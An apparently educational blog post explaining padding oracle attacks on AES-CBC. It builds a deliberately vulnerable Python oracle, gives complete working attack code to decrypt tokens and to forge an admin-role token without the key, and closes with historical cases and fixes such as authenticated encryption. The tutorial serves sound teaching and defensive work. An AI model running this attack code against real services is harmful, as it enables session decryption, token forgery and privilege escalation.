## Building a Padding Oracle Attack Against AES-CBC
---

I've been studying the history of TLS attacks recently (POODLE, BEAST, Lucky Thirteen, Bleichenbacher, DROWN), and one idea comes up repeatedly: the **padding oracle**. It's behind a surprising number of those attacks, and it still shows up in web apps that encrypt cookies or tokens with AES in CBC mode.

It is also an attack that can seem implausible at first: decrypting data without the key, using only error responses. Implementing it myself was the best way to understand it, so this post builds a vulnerable server and attacks it step by step.


### Background: Block Ciphers and CBC Mode
---

AES is a **block cipher**. It always encrypts exactly 16 bytes at a time. To encrypt a longer message, it is split into 16-byte blocks, and the rules for how those blocks get chained together are called a **mode of operation**.

The most obvious approach (encrypting each block separately, called ECB) is insecure because identical plaintext blocks give identical ciphertext blocks, which leaks patterns. So for a long time the standard choice was **CBC** (Cipher Block Chaining).

In CBC, every plaintext block gets XORed with the **previous ciphertext block** before being encrypted. The first block has no previous block, so it uses a random **IV** (initialization vector) instead.

```
Encryption:

     P1              P2              P3
      |               |               |
IV -->XOR    +------->XOR    +------->XOR
      |      |        |      |        |
   [AES_k]   |     [AES_k]   |     [AES_k]
      |      |        |      |        |
      C1 ----+        C2 ----+        C3
```

Decryption reverses the process. Each ciphertext block goes through AES decryption, and the result gets XORed with the previous ciphertext block to get the plaintext back:

```
Decryption:

P1 = AES_decrypt(C1) XOR IV
P2 = AES_decrypt(C2) XOR C1
P3 = AES_decrypt(C3) XOR C2
```

The second formula is the basis of the attack, so it helps to give `AES_decrypt(C2)` a name. I'll call it the **intermediate** value, `I2`. So:

```
P2 = I2 XOR C1
```

The intermediate depends only on the key and C2, and we don't know it. However, C1 is simply part of the ciphertext, which **we** send to the server. This is the critical detail.


### Background: Padding
---

Since AES only works on full 16-byte blocks, a message that isn't a multiple of 16 needs padding. The standard is **PKCS#7**: if you need N bytes of padding, add N bytes that each have the value N.

```
"HELLO" (5 bytes) needs 11 bytes of padding:
48 45 4c 4c 4f 0b 0b 0b 0b 0b 0b 0b 0b 0b 0b 0b

A message that's 14 bytes needs 2:
.. .. .. .. .. .. .. .. .. .. .. .. .. .. 02 02

A message that's already 16 bytes gets a whole extra block of padding:
10 10 10 10 10 10 10 10 10 10 10 10 10 10 10 10
```

When the server decrypts, it checks the padding and strips it. If the last byte is `03`, the last three bytes must all be `03`. If they aren't, the padding is invalid and the server returns an error.


### The Vulnerability
---

A **padding oracle** is any server that decrypts data you send it and **tells you whether the padding was valid**. It doesn't have to be an explicit message. It can be:

- a different error message ("invalid padding" vs "invalid session")
- a different HTTP status code (500 vs 403)
- a difference in how long the response takes

It reveals only one bit of information per request, valid or invalid, but that is enough to decrypt the entire message.

Here is my vulnerable "server". It encrypts tokens with AES-CBC, and the `oracle()` function stands in for any endpoint that leaks whether padding was OK:

```python
import os
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

KEY = os.urandom(16)


def encrypt(plaintext: bytes) -> bytes:
    iv = os.urandom(16)
    padder = padding.PKCS7(128).padder()
    padded = padder.update(plaintext) + padder.finalize()
    enc = Cipher(algorithms.AES(KEY), modes.CBC(iv)).encryptor()
    return iv + enc.update(padded) + enc.finalize()


def oracle(data: bytes) -> bool:
    """Returns True if the padding is valid. This is the whole bug."""
    iv, ct = data[:16], data[16:]
    dec = Cipher(algorithms.AES(KEY), modes.CBC(iv)).decryptor()
    padded = dec.update(ct) + dec.finalize()
    unpadder = padding.PKCS7(128).unpadder()
    try:
        unpadder.update(padded) + unpadder.finalize()
        return True
    except ValueError:
        return False
```

The key is random and the attacker never sees it.


### The Attack, One Byte at a Time
---

Consider a single block, C2. Instead of sending the real C1 in front of it, we send a **fake** block, C', that we control. The server computes:

```
P' = I2 XOR C'
```

Then it checks whether P' has valid padding.

**Step 1: the last byte.** Set C' to all zeros except the last byte, and try all 256 possible values for that last byte. For almost all of them, the padding will be invalid. But for one of them, the last byte of P' will come out as `01`, which is valid padding all by itself. The server says "valid".

When that happens, we know:

```
I2[15] XOR C'[15] = 0x01
so
I2[15] = C'[15] XOR 0x01
```

That reveals one byte of the intermediate value. Since the real plaintext is `P2 = I2 XOR C1`, we can now compute the last byte of the plaintext using the real C1, without the key.

**Step 2: the second to last byte.** Now we want the plaintext to end in `02 02`. We already know `I2[15]`, so we can set `C'[15] = I2[15] XOR 0x02` to force the last byte to `02`. Then we brute force `C'[14]` until the server says valid, which means byte 14 also came out as `02`. The same calculation gives `I2[14]`.

**Repeat.** Force the known bytes to `03 03`, brute force the next one, and so on, until all 16 bytes of the intermediate are known. Then XOR with the real previous block to get the plaintext. Repeat for every block.

That's at most 256 guesses per byte, usually about half that.

**One edge case:** in step 1, you might accidentally hit valid padding of `02 02` instead of `01` (if the second to last byte of P' happened to be `02`). To rule that out, change the second to last byte of C' and ask again. If it's still valid, it really was `01`.

Here is the attack code:

```python
from server import encrypt, oracle

BLOCK = 16
queries = 0


def ask(data):
    global queries
    queries += 1
    return oracle(data)


def crack_block(prev, block):
    intermediate = bytearray(BLOCK)
    for pad in range(1, BLOCK + 1):
        pos = BLOCK - pad
        fake = bytearray(BLOCK)
        for i in range(pos + 1, BLOCK):
            fake[i] = intermediate[i] ^ pad
        for guess in range(256):
            fake[pos] = guess
            if ask(bytes(fake) + block):
                if pad == 1:
                    # make sure we didn't accidentally hit \x02\x02 etc
                    check = bytearray(fake)
                    check[pos - 1] ^= 0xFF
                    if not ask(bytes(check) + block):
                        continue
                intermediate[pos] = guess ^ pad
                break
    return bytes(i ^ p for i, p in zip(intermediate, prev)), bytes(intermediate)


def crack(ciphertext):
    blocks = [ciphertext[i:i + BLOCK] for i in range(0, len(ciphertext), BLOCK)]
    plaintext = b""
    for n in range(1, len(blocks)):
        pt, inter = crack_block(blocks[n - 1], blocks[n])
        print(f"block {n}: intermediate={inter.hex()} plaintext={pt!r}")
        plaintext += pt
    return plaintext[:-plaintext[-1]]


if __name__ == "__main__":
    ct = encrypt(b'{"user":"joey","role":"user","session":"7f3a9c"}')
    print(f"ciphertext ({len(ct)} bytes): {ct.hex()}")
    print()
    result = crack(ct)
    print()
    print(f"recovered: {result.decode()}")
    print(f"oracle queries: {queries}")
```

Running it:

```
$ python3 attack.py
ciphertext (80 bytes): 8f74693fa4cde178732a29e3310da50c1ab36a60e5cb425bce5dbf18ae93a696b0ec412c6412f8153722d1e0ae02ce3d29d285b9ffa5353a70717a128509ca9deb8939352677a46b948c0658bfc22b22

block 1: intermediate=f4561c4cc1bfc34251404686482f892e plaintext=b'{"user":"joey","'
block 2: intermediate=68dc0605c7f1602ebd38cd3a82b1d5f3 plaintext=b'role":"user","se'
block 3: intermediate=c39f28430a30c2370044e2819761ec40 plaintext=b'ssion":"7f3a9c"}'
block 4: intermediate=39c295a9efb5252a60616a029519da8d plaintext=b'\x10\x10\x10\x10\x10\x10\x10\x10\x10\x10\x10\x10\x10\x10\x10\x10'

recovered: {"user":"joey","role":"user","session":"7f3a9c"}
oracle queries: 7707
```

The entire token is decrypted without access to the key. 7707 requests for 64 bytes works out to about 120 per byte, which lines up with "about half of 256". You can even see the full block of `0x10` padding at the end, since the message happened to be exactly 48 bytes.


### Forging Ciphertext
---

Decryption is serious, but the same technique also allows an attacker to **encrypt** arbitrary data.

Consider the process in reverse. Pick any random block to be the last ciphertext block. Use the oracle to learn its intermediate value. Now you can choose the block **before** it to be `intermediate XOR the plaintext you want`, and that last block will decrypt to exactly your chosen text. Then treat that new block as the target, learn its intermediate, and keep working backwards until you reach the IV.

```python
def forge(plaintext: bytes) -> bytes:
    pad = BLOCK - len(plaintext) % BLOCK
    plaintext += bytes([pad]) * pad
    blocks = [plaintext[i:i + BLOCK] for i in range(0, len(plaintext), BLOCK)]

    current = os.urandom(BLOCK)  # last ciphertext block can be anything
    out = current
    for pt_block in reversed(blocks):
        _, intermediate = crack_block(bytes(BLOCK), current)
        current = bytes(i ^ p for i, p in zip(intermediate, pt_block))
        out = current + out
    return out  # first block is the IV
```

```
$ python3 forge.py
forged: c64c7530f69ddb42777766a988ab0148a1b86add1f08f085e093be98f5c8b9ee9908a707f2375ce6d62be09d6638deb9
server decrypts it as: {"user":"joey","role":"admin"}
oracle queries: 4826
```

This is a valid encrypted token granting the admin role, created without the key. If an application assumes its encrypted cookies cannot be tampered with, which many do, its access control is fully compromised.


### Real-World Examples
---

- **Serge Vaudenay** described the attack against CBC padding in 2002.
- **ASP.NET (2010)**: Juliano Rizzo and Thai Duong used a padding oracle to decrypt and forge ASP.NET encrypted data, which could leak files like `web.config`. Microsoft patched it as MS10-070.
- **POODLE (2014)**: SSLv3 only checked the **last** byte of the padding, and attackers could force a downgrade to SSLv3, which turned it into a practical padding oracle against HTTPS cookies.
- **Lucky Thirteen (2013)**: TLS servers that returned the same error for bad padding still took slightly different amounts of time, and that timing difference was enough to build an oracle.
- **Bleichenbacher (1998)**: a different form of the same idea against RSA PKCS#1 v1.5 padding. It came back as **DROWN** (2016) and **ROBOT** (2017) years later.

For web application testing, PadBuster is the classic tool, and Burp is useful for identifying the oracle in the first place. The usual indicator is a different response when a byte in an encrypted cookie is modified compared to when it is left unchanged.


### Prevention
---

- **Use authenticated encryption.** AES-GCM or ChaCha20-Poly1305 include a tag that's checked before anything is decrypted, so tampered ciphertext is rejected immediately and you never reach a padding check.
- **If CBC is required, use encrypt-then-MAC.** Compute an HMAC over the ciphertext and verify it **first**, in constant time. If the MAC doesn't match, reject it without decrypting.
- **Identical error messages aren't enough.** Lucky Thirteen proved timing alone can leak the oracle.
- TLS 1.3 removed CBC cipher suites entirely.


### Summary
---

- In CBC, `plaintext = AES_decrypt(block) XOR previous_block`, and the attacker controls the previous block.
- If a server reveals whether padding is valid, that single bit per request is enough to recover the plaintext.
- Brute force one byte at a time to get valid padding, and each success reveals one byte of the intermediate value.
- XOR the intermediate with the real previous block to get the plaintext. No key needed.
- The same technique run in reverse lets you forge valid ciphertext for any message.
- Fix: authenticated encryption (GCM), or encrypt-then-MAC with the MAC checked first.

To understand this attack thoroughly, I recommend implementing it yourself rather than only running PadBuster. It takes an evening and makes the mechanics much clearer.
